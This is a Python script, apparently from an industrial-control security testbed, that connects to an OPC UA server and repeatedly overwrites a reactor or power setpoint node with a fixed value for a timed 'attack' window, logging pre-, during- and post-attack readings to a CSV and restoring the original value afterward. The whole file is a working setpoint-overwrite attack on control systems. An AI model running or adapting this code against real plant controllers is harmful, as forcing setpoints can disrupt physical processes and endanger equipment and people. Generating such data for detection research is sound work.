import asyncio
import csv
from datetime import datetime, timezone
from pathlib import Path

from asyncua import Node, Client
import ans.ans.constants.opcua as opcua

# symbolic key to target
KEY = "CTRL_RXPowerSetpoint"

TARGET_VALUE = 20

# durations in seconds
PRE_ATTACK_SECONDS = 3
ATTACK_DURATION_SECONDS = 30
POST_ATTACK_SECONDS = 3
ATTACK_WRITE_RATE = 2
POLL_INTERVAL_SECONDS = 1

CSV_PATH = Path(__file__).resolve().parent / "values" / "overwrite_attack.csv"


def _ensure_csv():
    CSV_PATH.parent.mkdir(parents=True, exist_ok=True)
    if not CSV_PATH.exists() or CSV_PATH.stat().st_size == 0:
        with CSV_PATH.open("w", newline="", encoding="utf-8") as f:
            writer = csv.writer(f)
            writer.writerow(["utc_ts", "nodeid", "phase", "value"])


async def overwrite_attack(client: Client, node: Node, target: float,
                           duration: float, rate: float):
    original_value = None
    try:
        original_value = await node.read_value()
    except Exception:
        original_value = None

    interval = 1.0 / rate if rate and rate > 0 else 1.0
    loop = asyncio.get_event_loop()
    end = loop.time() + duration if duration and duration > 0 else None

    try:
        while True:
            try:
                await node.write_value(float(target))
            except Exception:
                pass

            if end is not None and loop.time() >= end:
                break
            await asyncio.sleep(interval)
    finally:
        # restore the original value
        if original_value is not None:
            try:
                await node.write_value(original_value)
            except Exception:
                pass


async def _collector(node: Node, nodeid: str, attack_start_ts: float, attack_end_ts: float, stop_event: asyncio.Event):
    """Collect node values to CSV and label each row as pre/attack/post based on provided timestamps."""
    _ensure_csv()
    loop = asyncio.get_event_loop()
    while not stop_event.is_set():
        now = loop.time()
        if now < attack_start_ts:
            phase = "pre"
        elif now < attack_end_ts:
            phase = "attack"
        else:
            phase = "post"

        try:
            val = await node.read_value()
        except Exception:
            val = None

        try:
            with CSV_PATH.open("a", newline="", encoding="utf-8") as f:
                writer = csv.writer(f)
                writer.writerow([datetime.now(timezone.utc).isoformat(), nodeid, phase, repr(val)])
        except Exception:
            # keep going even if writing fails ;( happens rarely 
            pass

        await asyncio.sleep(POLL_INTERVAL_SECONDS)

async def main():
    url = "opc.tcp://10.2.1.10:53530/"
    async with Client(url=url) as client:
        await client.load_data_type_definitions()

        # resolve the node id for the key; fall back to ns=5;s=KEY if helper expects an Enum
        key = KEY
        try:
            nodeid = opcua.get_nodeid(key)
        except Exception:
            nodeid = f"ns=5;s={key}"

        node = client.get_node(nodeid)

        loop = asyncio.get_event_loop()
        start_ts = loop.time()
        attack_start_ts = start_ts + PRE_ATTACK_SECONDS
        attack_end_ts = attack_start_ts + ATTACK_DURATION_SECONDS
        post_end_ts = attack_end_ts + POST_ATTACK_SECONDS

        # start the collector 
        stop_event = asyncio.Event()
        collector_task = asyncio.create_task(_collector(node, nodeid, attack_start_ts, attack_end_ts, stop_event))

        # wait until attack start
        await asyncio.sleep(max(0.0, PRE_ATTACK_SECONDS))

        # launch the overwrite attack 
        attack_task = asyncio.create_task(overwrite_attack(client, node, TARGET_VALUE, ATTACK_DURATION_SECONDS, ATTACK_WRITE_RATE))

        # wait for attack to finish
        await attack_task

        # wait the post-collection period
        await asyncio.sleep(max(0.0, POST_ATTACK_SECONDS))

        # stop collector and wait for it to finish
        stop_event.set()
        await collector_task


if __name__ == "__main__":
    try:
        asyncio.run(main())
    except KeyboardInterrupt:
        print("Interrupted, exiting")